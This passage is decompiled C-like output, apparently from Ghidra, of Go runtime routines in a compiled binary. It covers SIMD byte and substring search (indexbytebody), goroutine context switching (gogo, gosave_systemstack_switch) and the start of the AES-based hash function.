                   (ushort)(SUB161(auVar8 >> 0x3f,0) & 1) << 7 |
                   (ushort)(SUB161(auVar8 >> 0x47,0) & 1) << 8 |
                   (ushort)(SUB161(auVar8 >> 0x4f,0) & 1) << 9 |
                   (ushort)(SUB161(auVar8 >> 0x57,0) & 1) << 10 |
                   (ushort)(SUB161(auVar8 >> 0x5f,0) & 1) << 0xb |
                   (ushort)(SUB161(auVar8 >> 0x67,0) & 1) << 0xc |
                   (ushort)(SUB161(auVar8 >> 0x6f,0) & 1) << 0xd |
                   (ushort)(SUB161(auVar8 >> 0x77,0) & 1) << 0xe | (ushort)(auVar8[0xf] >> 7) << 0xf
                  ) == 0xffff) goto LAB_004038a6;
      param_1 = (undefined1 (*) [32])(*param_1 + 1);
    } while (param_1 < (undefined1 (*) [32])(*pauVar6 + param_3 + 0x11));
  }
  else if (in_RAX < 0x20) {
    pauVar6 = (undefined1 (*) [32])((long)param_1 + ((param_3 + 1) - in_RAX));
    pcVar1 = param_5[-1] + in_RAX + 0x10;
    do {
      while (auVar9[0] = -((*param_1)[0] == (*param_5)[0]),
            auVar9[1] = -((*param_1)[1] == (*param_5)[1]),
            auVar9[2] = -((*param_1)[2] == (*param_5)[2]),
            auVar9[3] = -((*param_1)[3] == (*param_5)[3]),
            auVar9[4] = -((*param_1)[4] == (*param_5)[4]),
            auVar9[5] = -((*param_1)[5] == (*param_5)[5]),
            auVar9[6] = -((*param_1)[6] == (*param_5)[6]),
            auVar9[7] = -((*param_1)[7] == (*param_5)[7]),
            auVar9[8] = -((*param_1)[8] == (*param_5)[8]),
            auVar9[9] = -((*param_1)[9] == (*param_5)[9]),
            auVar9[10] = -((*param_1)[10] == (*param_5)[10]),
            auVar9[0xb] = -((*param_1)[0xb] == (*param_5)[0xb]),
            auVar9[0xc] = -((*param_1)[0xc] == (*param_5)[0xc]),
            auVar9[0xd] = -((*param_1)[0xd] == (*param_5)[0xd]),
            auVar9[0xe] = -((*param_1)[0xe] == (*param_5)[0xe]),
            auVar9[0xf] = -((*param_1)[0xf] == (*param_5)[0xf]),
            (ushort)((ushort)(SUB161(auVar9 >> 7,0) & 1) |
                     (ushort)(SUB161(auVar9 >> 0xf,0) & 1) << 1 |
                     (ushort)(SUB161(auVar9 >> 0x17,0) & 1) << 2 |
                     (ushort)(SUB161(auVar9 >> 0x1f,0) & 1) << 3 |
                     (ushort)(SUB161(auVar9 >> 0x27,0) & 1) << 4 |
                     (ushort)(SUB161(auVar9 >> 0x2f,0) & 1) << 5 |
                     (ushort)(SUB161(auVar9 >> 0x37,0) & 1) << 6 |
                     (ushort)(SUB161(auVar9 >> 0x3f,0) & 1) << 7 |
                     (ushort)(SUB161(auVar9 >> 0x47,0) & 1) << 8 |
                     (ushort)(SUB161(auVar9 >> 0x4f,0) & 1) << 9 |
                     (ushort)(SUB161(auVar9 >> 0x57,0) & 1) << 10 |
                     (ushort)(SUB161(auVar9 >> 0x5f,0) & 1) << 0xb |
                     (ushort)(SUB161(auVar9 >> 0x67,0) & 1) << 0xc |
                     (ushort)(SUB161(auVar9 >> 0x6f,0) & 1) << 0xd |
                     (ushort)(SUB161(auVar9 >> 0x77,0) & 1) << 0xe |
                    (ushort)(auVar9[0xf] >> 7) << 0xf) != 0xffff) {
        param_1 = (undefined1 (*) [32])(*param_1 + 1);
        if (pauVar6 <= param_1) goto LAB_0040382e;
      }
      pcVar2 = param_1[-1] + in_RAX + 0x10;
      auVar10[0] = -(*pcVar2 == *pcVar1);
      auVar10[1] = -(pcVar2[1] == pcVar1[1]);
      auVar10[2] = -(pcVar2[2] == pcVar1[2]);
      auVar10[3] = -(pcVar2[3] == pcVar1[3]);
      auVar10[4] = -(pcVar2[4] == pcVar1[4]);
      auVar10[5] = -(pcVar2[5] == pcVar1[5]);
      auVar10[6] = -(pcVar2[6] == pcVar1[6]);
      auVar10[7] = -(pcVar2[7] == pcVar1[7]);
      auVar10[8] = -(pcVar2[8] == pcVar1[8]);
      auVar10[9] = -(pcVar2[9] == pcVar1[9]);
      auVar10[10] = -(pcVar2[10] == pcVar1[10]);
      auVar10[0xb] = -(pcVar2[0xb] == pcVar1[0xb]);
      auVar10[0xc] = -(pcVar2[0xc] == pcVar1[0xc]);
      auVar10[0xd] = -(pcVar2[0xd] == pcVar1[0xd]);
      auVar10[0xe] = -(pcVar2[0xe] == pcVar1[0xe]);
      auVar10[0xf] = -(pcVar2[0xf] == pcVar1[0xf]);
      if ((ushort)((ushort)(SUB161(auVar10 >> 7,0) & 1) |
                   (ushort)(SUB161(auVar10 >> 0xf,0) & 1) << 1 |
                   (ushort)(SUB161(auVar10 >> 0x17,0) & 1) << 2 |
                   (ushort)(SUB161(auVar10 >> 0x1f,0) & 1) << 3 |
                   (ushort)(SUB161(auVar10 >> 0x27,0) & 1) << 4 |
                   (ushort)(SUB161(auVar10 >> 0x2f,0) & 1) << 5 |
                   (ushort)(SUB161(auVar10 >> 0x37,0) & 1) << 6 |
                   (ushort)(SUB161(auVar10 >> 0x3f,0) & 1) << 7 |
                   (ushort)(SUB161(auVar10 >> 0x47,0) & 1) << 8 |
                   (ushort)(SUB161(auVar10 >> 0x4f,0) & 1) << 9 |
                   (ushort)(SUB161(auVar10 >> 0x57,0) & 1) << 10 |
                   (ushort)(SUB161(auVar10 >> 0x5f,0) & 1) << 0xb |
                   (ushort)(SUB161(auVar10 >> 0x67,0) & 1) << 0xc |
                   (ushort)(SUB161(auVar10 >> 0x6f,0) & 1) << 0xd |
                   (ushort)(SUB161(auVar10 >> 0x77,0) & 1) << 0xe |
                  (ushort)(auVar10[0xf] >> 7) << 0xf) == 0xffff) goto LAB_004038a6;
      param_1 = (undefined1 (*) [32])(*param_1 + 1);
    } while (param_1 < pauVar6);
  }
  else if (in_RAX < 0x21) {
    pauVar6 = param_1 + -1;
    do {
      auVar3 = vpcmpeqb_avx2(*param_1,*param_5);
      if (((uint)(SUB321(auVar3 >> 7,0) & 1) | (uint)(SUB321(auVar3 >> 0xf,0) & 1) << 1 |
           (uint)(SUB321(auVar3 >> 0x17,0) & 1) << 2 | (uint)(SUB321(auVar3 >> 0x1f,0) & 1) << 3 |
           (uint)(SUB321(auVar3 >> 0x27,0) & 1) << 4 | (uint)(SUB321(auVar3 >> 0x2f,0) & 1) << 5 |
           (uint)(SUB321(auVar3 >> 0x37,0) & 1) << 6 | (uint)(SUB321(auVar3 >> 0x3f,0) & 1) << 7 |
           (uint)(SUB321(auVar3 >> 0x47,0) & 1) << 8 | (uint)(SUB321(auVar3 >> 0x4f,0) & 1) << 9 |
           (uint)(SUB321(auVar3 >> 0x57,0) & 1) << 10 | (uint)(SUB321(auVar3 >> 0x5f,0) & 1) << 0xb
           | (uint)(SUB321(auVar3 >> 0x67,0) & 1) << 0xc |
           (uint)(SUB321(auVar3 >> 0x6f,0) & 1) << 0xd | (uint)(SUB321(auVar3 >> 0x77,0) & 1) << 0xe
           | (uint)SUB321(auVar3 >> 0x7f,0) << 0xf | (uint)(SUB321(auVar3 >> 0x87,0) & 1) << 0x10 |
           (uint)(SUB321(auVar3 >> 0x8f,0) & 1) << 0x11 |
           (uint)(SUB321(auVar3 >> 0x97,0) & 1) << 0x12 |
           (uint)(SUB321(auVar3 >> 0x9f,0) & 1) << 0x13 |
           (uint)(SUB321(auVar3 >> 0xa7,0) & 1) << 0x14 |
           (uint)(SUB321(auVar3 >> 0xaf,0) & 1) << 0x15 |
           (uint)(SUB321(auVar3 >> 0xb7,0) & 1) << 0x16 | (uint)SUB321(auVar3 >> 0xbf,0) << 0x17 |
           (uint)(SUB321(auVar3 >> 199,0) & 1) << 0x18 |
           (uint)(SUB321(auVar3 >> 0xcf,0) & 1) << 0x19 |
           (uint)(SUB321(auVar3 >> 0xd7,0) & 1) << 0x1a |
           (uint)(SUB321(auVar3 >> 0xdf,0) & 1) << 0x1b |
           (uint)(SUB321(auVar3 >> 0xe7,0) & 1) << 0x1c |
           (uint)(SUB321(auVar3 >> 0xef,0) & 1) << 0x1d |
           (uint)(SUB321(auVar3 >> 0xf7,0) & 1) << 0x1e | (uint)(byte)(auVar3[0x1f] >> 7) << 0x1f)
          == 0xffffffff) goto LAB_004038a6;
      param_1 = (undefined1 (*) [32])(*param_1 + 1);
    } while (param_1 < (undefined1 (*) [32])(*pauVar6 + param_3 + 1));
  }
  else {
    pauVar6 = (undefined1 (*) [32])((long)param_1 + ((param_3 + 1) - in_RAX));
    do {
      while (auVar3 = vpcmpeqb_avx2(*param_1,*param_5),
            ((uint)(SUB321(auVar3 >> 7,0) & 1) | (uint)(SUB321(auVar3 >> 0xf,0) & 1) << 1 |
             (uint)(SUB321(auVar3 >> 0x17,0) & 1) << 2 | (uint)(SUB321(auVar3 >> 0x1f,0) & 1) << 3 |
             (uint)(SUB321(auVar3 >> 0x27,0) & 1) << 4 | (uint)(SUB321(auVar3 >> 0x2f,0) & 1) << 5 |
             (uint)(SUB321(auVar3 >> 0x37,0) & 1) << 6 | (uint)(SUB321(auVar3 >> 0x3f,0) & 1) << 7 |
             (uint)(SUB321(auVar3 >> 0x47,0) & 1) << 8 | (uint)(SUB321(auVar3 >> 0x4f,0) & 1) << 9 |
             (uint)(SUB321(auVar3 >> 0x57,0) & 1) << 10 |
             (uint)(SUB321(auVar3 >> 0x5f,0) & 1) << 0xb |
             (uint)(SUB321(auVar3 >> 0x67,0) & 1) << 0xc |
             (uint)(SUB321(auVar3 >> 0x6f,0) & 1) << 0xd |
             (uint)(SUB321(auVar3 >> 0x77,0) & 1) << 0xe | (uint)SUB321(auVar3 >> 0x7f,0) << 0xf |
             (uint)(SUB321(auVar3 >> 0x87,0) & 1) << 0x10 |
             (uint)(SUB321(auVar3 >> 0x8f,0) & 1) << 0x11 |
             (uint)(SUB321(auVar3 >> 0x97,0) & 1) << 0x12 |
             (uint)(SUB321(auVar3 >> 0x9f,0) & 1) << 0x13 |
             (uint)(SUB321(auVar3 >> 0xa7,0) & 1) << 0x14 |
             (uint)(SUB321(auVar3 >> 0xaf,0) & 1) << 0x15 |
             (uint)(SUB321(auVar3 >> 0xb7,0) & 1) << 0x16 | (uint)SUB321(auVar3 >> 0xbf,0) << 0x17 |
             (uint)(SUB321(auVar3 >> 199,0) & 1) << 0x18 |
             (uint)(SUB321(auVar3 >> 0xcf,0) & 1) << 0x19 |
             (uint)(SUB321(auVar3 >> 0xd7,0) & 1) << 0x1a |
             (uint)(SUB321(auVar3 >> 0xdf,0) & 1) << 0x1b |
             (uint)(SUB321(auVar3 >> 0xe7,0) & 1) << 0x1c |
             (uint)(SUB321(auVar3 >> 0xef,0) & 1) << 0x1d |
             (uint)(SUB321(auVar3 >> 0xf7,0) & 1) << 0x1e | (uint)(byte)(auVar3[0x1f] >> 7) << 0x1f)
            == 0xffffffff) {
        auVar3 = vpcmpeqb_avx2(*(undefined1 (*) [32])(param_1[-1] + in_RAX),
                               *(undefined1 (*) [32])(param_5[-1] + in_RAX));
        if (((uint)(SUB321(auVar3 >> 7,0) & 1) | (uint)(SUB321(auVar3 >> 0xf,0) & 1) << 1 |
             (uint)(SUB321(auVar3 >> 0x17,0) & 1) << 2 | (uint)(SUB321(auVar3 >> 0x1f,0) & 1) << 3 |
             (uint)(SUB321(auVar3 >> 0x27,0) & 1) << 4 | (uint)(SUB321(auVar3 >> 0x2f,0) & 1) << 5 |
             (uint)(SUB321(auVar3 >> 0x37,0) & 1) << 6 | (uint)(SUB321(auVar3 >> 0x3f,0) & 1) << 7 |
             (uint)(SUB321(auVar3 >> 0x47,0) & 1) << 8 | (uint)(SUB321(auVar3 >> 0x4f,0) & 1) << 9 |
             (uint)(SUB321(auVar3 >> 0x57,0) & 1) << 10 |
             (uint)(SUB321(auVar3 >> 0x5f,0) & 1) << 0xb |
             (uint)(SUB321(auVar3 >> 0x67,0) & 1) << 0xc |
             (uint)(SUB321(auVar3 >> 0x6f,0) & 1) << 0xd |
             (uint)(SUB321(auVar3 >> 0x77,0) & 1) << 0xe | (uint)SUB321(auVar3 >> 0x7f,0) << 0xf |
             (uint)(SUB321(auVar3 >> 0x87,0) & 1) << 0x10 |
             (uint)(SUB321(auVar3 >> 0x8f,0) & 1) << 0x11 |
             (uint)(SUB321(auVar3 >> 0x97,0) & 1) << 0x12 |
             (uint)(SUB321(auVar3 >> 0x9f,0) & 1) << 0x13 |
             (uint)(SUB321(auVar3 >> 0xa7,0) & 1) << 0x14 |
             (uint)(SUB321(auVar3 >> 0xaf,0) & 1) << 0x15 |
             (uint)(SUB321(auVar3 >> 0xb7,0) & 1) << 0x16 | (uint)SUB321(auVar3 >> 0xbf,0) << 0x17 |
             (uint)(SUB321(auVar3 >> 199,0) & 1) << 0x18 |
             (uint)(SUB321(auVar3 >> 0xcf,0) & 1) << 0x19 |
             (uint)(SUB321(auVar3 >> 0xd7,0) & 1) << 0x1a |
             (uint)(SUB321(auVar3 >> 0xdf,0) & 1) << 0x1b |
             (uint)(SUB321(auVar3 >> 0xe7,0) & 1) << 0x1c |
             (uint)(SUB321(auVar3 >> 0xef,0) & 1) << 0x1d |
             (uint)(SUB321(auVar3 >> 0xf7,0) & 1) << 0x1e | (uint)(byte)(auVar3[0x1f] >> 7) << 0x1f)
            == 0xffffffff) goto LAB_004038a6;
        param_1 = (undefined1 (*) [32])(*param_1 + 1);
        if (pauVar6 <= param_1) goto LAB_0040382e;
      }
      param_1 = (undefined1 (*) [32])(*param_1 + 1);
    } while (param_1 < pauVar6);
  }
LAB_0040382e:
  *in_R11 = -1;
  return;
}

// ---- indexbytebody @ 00403940 ----

void indexbytebody(undefined8 param_1,undefined1 (*param_2) [32],undefined8 param_3,
                 undefined8 param_4,ulong *param_5)

{
  undefined1 (*pauVar1) [32];
  char *pcVar2;
  uint uVar3;
  ushort uVar4;
  char in_AL;
  uint uVar5;
  uint unaff_EBX;
  undefined4 unaff_0000001c;
  undefined1 (*pauVar6) [32];
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  undefined1 auVar10 [16];
  undefined1 auVar11 [32];
  undefined1 auVar12 [32];
  
  if (CONCAT44(unaff_0000001c,unaff_EBX) < 0x10) {
    if (CONCAT44(unaff_0000001c,unaff_EBX) != 0) {
      if (((ulong)(*param_2 + 0x10) & 0xff0) == 0) {
        pcVar2 = param_2[-1] + CONCAT44(unaff_0000001c,unaff_EBX) + 0x10;
        auVar10[0] = -(*pcVar2 == in_AL);
        auVar10[1] = -(pcVar2[1] == in_AL);
        auVar10[2] = -(pcVar2[2] == in_AL);
        auVar10[3] = -(pcVar2[3] == in_AL);
        auVar10[4] = -(pcVar2[4] == in_AL);
        auVar10[5] = -(pcVar2[5] == in_AL);
        auVar10[6] = -(pcVar2[6] == in_AL);
        auVar10[7] = -(pcVar2[7] == in_AL);
        auVar10[8] = -(pcVar2[8] == in_AL);
        auVar10[9] = -(pcVar2[9] == in_AL);
        auVar10[10] = -(pcVar2[10] == in_AL);
        auVar10[0xb] = -(pcVar2[0xb] == in_AL);
        auVar10[0xc] = -(pcVar2[0xc] == in_AL);
        auVar10[0xd] = -(pcVar2[0xd] == in_AL);
        auVar10[0xe] = -(pcVar2[0xe] == in_AL);
        auVar10[0xf] = -(pcVar2[0xf] == in_AL);
        uVar5 = ((uint)(ushort)((ushort)(SUB161(auVar10 >> 7,0) & 1) |
                                (ushort)(SUB161(auVar10 >> 0xf,0) & 1) << 1 |
                                (ushort)(SUB161(auVar10 >> 0x17,0) & 1) << 2 |
                                (ushort)(SUB161(auVar10 >> 0x1f,0) & 1) << 3 |
                                (ushort)(SUB161(auVar10 >> 0x27,0) & 1) << 4 |
                                (ushort)(SUB161(auVar10 >> 0x2f,0) & 1) << 5 |
                                (ushort)(SUB161(auVar10 >> 0x37,0) & 1) << 6 |
                                (ushort)(SUB161(auVar10 >> 0x3f,0) & 1) << 7 |
                                (ushort)(SUB161(auVar10 >> 0x47,0) & 1) << 8 |
                                (ushort)(SUB161(auVar10 >> 0x4f,0) & 1) << 9 |
                                (ushort)(SUB161(auVar10 >> 0x57,0) & 1) << 10 |
                                (ushort)(SUB161(auVar10 >> 0x5f,0) & 1) << 0xb |
                                (ushort)(SUB161(auVar10 >> 0x67,0) & 1) << 0xc |
                                (ushort)(SUB161(auVar10 >> 0x6f,0) & 1) << 0xd |
                                (ushort)(SUB161(auVar10 >> 0x77,0) & 1) << 0xe |
                               (ushort)(auVar10[0xf] >> 7) << 0xf) << ((byte)unaff_EBX & 0x1f)) >>
                0x10;
        uVar3 = 0;
        if (uVar5 != 0) {
          for (; (uVar5 >> uVar3 & 1) == 0; uVar3 = uVar3 + 1) {
          }
        }
        if (uVar5 != 0) {
          *param_5 = (ulong)uVar3;
          return;
        }
      }
      else {
        auVar9[0] = -((*param_2)[0] == in_AL);
        auVar9[1] = -((*param_2)[1] == in_AL);
        auVar9[2] = -((*param_2)[2] == in_AL);
        auVar9[3] = -((*param_2)[3] == in_AL);
        auVar9[4] = -((*param_2)[4] == in_AL);
        auVar9[5] = -((*param_2)[5] == in_AL);
        auVar9[6] = -((*param_2)[6] == in_AL);
        auVar9[7] = -((*param_2)[7] == in_AL);
        auVar9[8] = -((*param_2)[8] == in_AL);
        auVar9[9] = -((*param_2)[9] == in_AL);
        auVar9[10] = -((*param_2)[10] == in_AL);
        auVar9[0xb] = -((*param_2)[0xb] == in_AL);
        auVar9[0xc] = -((*param_2)[0xc] == in_AL);
        auVar9[0xd] = -((*param_2)[0xd] == in_AL);
        auVar9[0xe] = -((*param_2)[0xe] == in_AL);
        auVar9[0xf] = -((*param_2)[0xf] == in_AL);
        uVar4 = (ushort)(SUB161(auVar9 >> 7,0) & 1) | (ushort)(SUB161(auVar9 >> 0xf,0) & 1) << 1 |
                (ushort)(SUB161(auVar9 >> 0x17,0) & 1) << 2 |
                (ushort)(SUB161(auVar9 >> 0x1f,0) & 1) << 3 |
                (ushort)(SUB161(auVar9 >> 0x27,0) & 1) << 4 |
                (ushort)(SUB161(auVar9 >> 0x2f,0) & 1) << 5 |
                (ushort)(SUB161(auVar9 >> 0x37,0) & 1) << 6 |
                (ushort)(SUB161(auVar9 >> 0x3f,0) & 1) << 7 |
                (ushort)(SUB161(auVar9 >> 0x47,0) & 1) << 8 |
                (ushort)(SUB161(auVar9 >> 0x4f,0) & 1) << 9 |
                (ushort)(SUB161(auVar9 >> 0x57,0) & 1) << 10 |
                (ushort)(SUB161(auVar9 >> 0x5f,0) & 1) << 0xb |
                (ushort)(SUB161(auVar9 >> 0x67,0) & 1) << 0xc |
                (ushort)(SUB161(auVar9 >> 0x6f,0) & 1) << 0xd |
                (ushort)(SUB161(auVar9 >> 0x77,0) & 1) << 0xe | (ushort)(auVar9[0xf] >> 7) << 0xf;
        uVar3 = 0;
        if (uVar4 != 0) {
          for (; (uVar4 >> uVar3 & 1) == 0; uVar3 = uVar3 + 1) {
          }
        }
        if ((uVar4 != 0) && (uVar3 < unaff_EBX)) {
          *param_5 = (ulong)uVar3;
          return;
        }
      }
    }
  }
  else {
    if ((0x20 < CONCAT44(unaff_0000001c,unaff_EBX)) && (DAT_0071fca4 == '\x01')) {
      pauVar1 = (undefined1 (*) [32])(param_2[-1] + CONCAT44(unaff_0000001c,unaff_EBX));
      auVar11[1] = in_AL;
      auVar11[0] = in_AL;
      auVar11[2] = in_AL;
      auVar11[3] = in_AL;
      auVar11[4] = in_AL;
      auVar11[5] = in_AL;
      auVar11[6] = in_AL;
      auVar11[7] = in_AL;
      auVar11[8] = in_AL;
      auVar11[9] = in_AL;
      auVar11[10] = in_AL;
      auVar11[0xb] = in_AL;
      auVar11[0xc] = in_AL;
      auVar11[0xd] = in_AL;
      auVar11[0xe] = in_AL;
      auVar11[0xf] = in_AL;
      auVar11[0x10] = in_AL;
      auVar11[0x11] = in_AL;
      auVar11[0x12] = in_AL;
      auVar11[0x13] = in_AL;
      auVar11[0x14] = in_AL;
      auVar11[0x15] = in_AL;
      auVar11[0x16] = in_AL;
      auVar11[0x17] = in_AL;
      auVar11[0x18] = in_AL;
      auVar11[0x19] = in_AL;
      auVar11[0x1a] = in_AL;
      auVar11[0x1b] = in_AL;
      auVar11[0x1c] = in_AL;
      auVar11[0x1d] = in_AL;
      auVar11[0x1e] = in_AL;
      auVar11[0x1f] = in_AL;
      pauVar6 = param_2;
      do {
        auVar12 = vpcmpeqb_avx2(*pauVar6,auVar11);
        if (auVar12 != (undefined1  [32])0x0) goto LAB_00403a55;
        pauVar6 = pauVar6 + 1;
      } while ((long)pauVar6 < (long)pauVar1);
      auVar12 = vpcmpeqb_avx2(*pauVar1,auVar11);
      pauVar6 = pauVar1;
      if (auVar12 == (undefined1  [32])0x0) {
        *param_5 = 0xffffffffffffffff;
        return;
      }
LAB_00403a55:
      uVar5 = (uint)(SUB321(auVar12 >> 7,0) & 1) | (uint)(SUB321(auVar12 >> 0xf,0) & 1) << 1 |
              (uint)(SUB321(auVar12 >> 0x17,0) & 1) << 2 |
              (uint)(SUB321(auVar12 >> 0x1f,0) & 1) << 3 |
              (uint)(SUB321(auVar12 >> 0x27,0) & 1) << 4 |
              (uint)(SUB321(auVar12 >> 0x2f,0) & 1) << 5 |
              (uint)(SUB321(auVar12 >> 0x37,0) & 1) << 6 |
              (uint)(SUB321(auVar12 >> 0x3f,0) & 1) << 7 |
              (uint)(SUB321(auVar12 >> 0x47,0) & 1) << 8 |
              (uint)(SUB321(auVar12 >> 0x4f,0) & 1) << 9 |
              (uint)(SUB321(auVar12 >> 0x57,0) & 1) << 10 |
              (uint)(SUB321(auVar12 >> 0x5f,0) & 1) << 0xb |
              (uint)(SUB321(auVar12 >> 0x67,0) & 1) << 0xc |
              (uint)(SUB321(auVar12 >> 0x6f,0) & 1) << 0xd |
              (uint)(SUB321(auVar12 >> 0x77,0) & 1) << 0xe | (uint)SUB321(auVar12 >> 0x7f,0) << 0xf
              | (uint)(SUB321(auVar12 >> 0x87,0) & 1) << 0x10 |
              (uint)(SUB321(auVar12 >> 0x8f,0) & 1) << 0x11 |
              (uint)(SUB321(auVar12 >> 0x97,0) & 1) << 0x12 |
              (uint)(SUB321(auVar12 >> 0x9f,0) & 1) << 0x13 |
              (uint)(SUB321(auVar12 >> 0xa7,0) & 1) << 0x14 |
              (uint)(SUB321(auVar12 >> 0xaf,0) & 1) << 0x15 |
              (uint)(SUB321(auVar12 >> 0xb7,0) & 1) << 0x16 |
              (uint)SUB321(auVar12 >> 0xbf,0) << 0x17 | (uint)(SUB321(auVar12 >> 199,0) & 1) << 0x18
              | (uint)(SUB321(auVar12 >> 0xcf,0) & 1) << 0x19 |
              (uint)(SUB321(auVar12 >> 0xd7,0) & 1) << 0x1a |
              (uint)(SUB321(auVar12 >> 0xdf,0) & 1) << 0x1b |
              (uint)(SUB321(auVar12 >> 0xe7,0) & 1) << 0x1c |
              (uint)(SUB321(auVar12 >> 0xef,0) & 1) << 0x1d |
              (uint)(SUB321(auVar12 >> 0xf7,0) & 1) << 0x1e |
              (uint)(byte)(auVar12[0x1f] >> 7) << 0x1f;
      uVar3 = 0;
      if (uVar5 != 0) {
        for (; (uVar5 >> uVar3 & 1) == 0; uVar3 = uVar3 + 1) {
        }
      }
      *param_5 = (long)pauVar6 + ((ulong)uVar3 - (long)param_2);
      return;
    }
    pauVar1 = (undefined1 (*) [32])(param_2[-1] + CONCAT44(unaff_0000001c,unaff_EBX) + 0x10);
    for (pauVar6 = param_2; pauVar6 < pauVar1; pauVar6 = (undefined1 (*) [32])(*pauVar6 + 0x10)) {
      auVar7[0] = -((*pauVar6)[0] == in_AL);
      auVar7[1] = -((*pauVar6)[1] == in_AL);
      auVar7[2] = -((*pauVar6)[2] == in_AL);
      auVar7[3] = -((*pauVar6)[3] == in_AL);
      auVar7[4] = -((*pauVar6)[4] == in_AL);
      auVar7[5] = -((*pauVar6)[5] == in_AL);
      auVar7[6] = -((*pauVar6)[6] == in_AL);
      auVar7[7] = -((*pauVar6)[7] == in_AL);
      auVar7[8] = -((*pauVar6)[8] == in_AL);
      auVar7[9] = -((*pauVar6)[9] == in_AL);
      auVar7[10] = -((*pauVar6)[10] == in_AL);
      auVar7[0xb] = -((*pauVar6)[0xb] == in_AL);
      auVar7[0xc] = -((*pauVar6)[0xc] == in_AL);
      auVar7[0xd] = -((*pauVar6)[0xd] == in_AL);
      auVar7[0xe] = -((*pauVar6)[0xe] == in_AL);
      auVar7[0xf] = -((*pauVar6)[0xf] == in_AL);
      uVar4 = (ushort)(SUB161(auVar7 >> 7,0) & 1) | (ushort)(SUB161(auVar7 >> 0xf,0) & 1) << 1 |
              (ushort)(SUB161(auVar7 >> 0x17,0) & 1) << 2 |
              (ushort)(SUB161(auVar7 >> 0x1f,0) & 1) << 3 |
              (ushort)(SUB161(auVar7 >> 0x27,0) & 1) << 4 |
              (ushort)(SUB161(auVar7 >> 0x2f,0) & 1) << 5 |
              (ushort)(SUB161(auVar7 >> 0x37,0) & 1) << 6 |
              (ushort)(SUB161(auVar7 >> 0x3f,0) & 1) << 7 |
              (ushort)(SUB161(auVar7 >> 0x47,0) & 1) << 8 |
              (ushort)(SUB161(auVar7 >> 0x4f,0) & 1) << 9 |
              (ushort)(SUB161(auVar7 >> 0x57,0) & 1) << 10 |
              (ushort)(SUB161(auVar7 >> 0x5f,0) & 1) << 0xb |
              (ushort)(SUB161(auVar7 >> 0x67,0) & 1) << 0xc |
              (ushort)(SUB161(auVar7 >> 0x6f,0) & 1) << 0xd |
              (ushort)(SUB161(auVar7 >> 0x77,0) & 1) << 0xe | (ushort)(auVar7[0xf] >> 7) << 0xf;
      uVar3 = 0;
      if (uVar4 != 0) {
        for (; (uVar4 >> uVar3 & 1) == 0; uVar3 = uVar3 + 1) {
        }
      }
      if (uVar4 != 0) goto LAB_004039a6;
    }
    auVar8[0] = -((*pauVar1)[0] == in_AL);
    auVar8[1] = -((*pauVar1)[1] == in_AL);
    auVar8[2] = -((*pauVar1)[2] == in_AL);
    auVar8[3] = -((*pauVar1)[3] == in_AL);
    auVar8[4] = -((*pauVar1)[4] == in_AL);
    auVar8[5] = -((*pauVar1)[5] == in_AL);
    auVar8[6] = -((*pauVar1)[6] == in_AL);
    auVar8[7] = -((*pauVar1)[7] == in_AL);
    auVar8[8] = -((*pauVar1)[8] == in_AL);
    auVar8[9] = -((*pauVar1)[9] == in_AL);
    auVar8[10] = -((*pauVar1)[10] == in_AL);
    auVar8[0xb] = -((*pauVar1)[0xb] == in_AL);
    auVar8[0xc] = -((*pauVar1)[0xc] == in_AL);
    auVar8[0xd] = -((*pauVar1)[0xd] == in_AL);
    auVar8[0xe] = -((*pauVar1)[0xe] == in_AL);
    auVar8[0xf] = -((*pauVar1)[0xf] == in_AL);
    uVar4 = (ushort)(SUB161(auVar8 >> 7,0) & 1) | (ushort)(SUB161(auVar8 >> 0xf,0) & 1) << 1 |
            (ushort)(SUB161(auVar8 >> 0x17,0) & 1) << 2 |
            (ushort)(SUB161(auVar8 >> 0x1f,0) & 1) << 3 |
            (ushort)(SUB161(auVar8 >> 0x27,0) & 1) << 4 |
            (ushort)(SUB161(auVar8 >> 0x2f,0) & 1) << 5 |
            (ushort)(SUB161(auVar8 >> 0x37,0) & 1) << 6 |
            (ushort)(SUB161(auVar8 >> 0x3f,0) & 1) << 7 |
            (ushort)(SUB161(auVar8 >> 0x47,0) & 1) << 8 |
            (ushort)(SUB161(auVar8 >> 0x4f,0) & 1) << 9 |
            (ushort)(SUB161(auVar8 >> 0x57,0) & 1) << 10 |
            (ushort)(SUB161(auVar8 >> 0x5f,0) & 1) << 0xb |
            (ushort)(SUB161(auVar8 >> 0x67,0) & 1) << 0xc |
            (ushort)(SUB161(auVar8 >> 0x6f,0) & 1) << 0xd |
            (ushort)(SUB161(auVar8 >> 0x77,0) & 1) << 0xe | (ushort)(auVar8[0xf] >> 7) << 0xf;
    uVar3 = 0;
    if (uVar4 != 0) {
      for (; (uVar4 >> uVar3 & 1) == 0; uVar3 = uVar3 + 1) {
      }
    }
    pauVar6 = pauVar1;
    if (uVar4 != 0) {
LAB_004039a6:
      *param_5 = (long)pauVar6 + ((ulong)uVar3 - (long)param_2);
      return;
    }
  }
  *param_5 = 0xffffffffffffffff;
  return;
}

// ---- gogo @ 004802e0 ----

void gogo(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 uVar1;
  undefined8 *unaff_RBX;
  long in_FS_OFFSET;
  
  *(undefined8 *)(in_FS_OFFSET + -8) = param_3;
  uVar1 = unaff_RBX[3];
  *unaff_RBX = 0;
  unaff_RBX[3] = 0;
  unaff_RBX[5] = 0;
  (*(code *)unaff_RBX[1])(param_1,param_2,uVar1);
  return;
}

// ---- callRet @ 00480320 ----

void callRet(void)

{
  runtime.reflectcallmove();
  return;
}

// ---- gosave_systemstack_switch @ 00480360 ----

void gosave_systemstack_switch(void)

{
  undefined8 unaff_RBP;
  long unaff_R14;
  
  *(undefined1 **)(unaff_R14 + 0x40) = &LAB_00481068;
  *(undefined1 **)(unaff_R14 + 0x38) = &stack0x00000008;
  *(undefined8 *)(unaff_R14 + 0x60) = unaff_RBP;
  if (*(long *)(unaff_R14 + 0x50) != 0) {
    runtime.abort();
  }
  return;
}

// ---- aeshashbody @ 004803c0 ----
ulong aeshashbody(void)

{
  undefined1 (*in_RAX) [16];
  ulong in_RCX;
  ulong uVar1;
  undefined8 unaff_RBX;
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined1 auVar5 [16];
  undefined1 auVar6 [16];
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  undefined1 auVar10 [16];
  
  auVar2._8_8_ = in_RCX & 0xffff;
  auVar2._0_8_ = unaff_RBX;
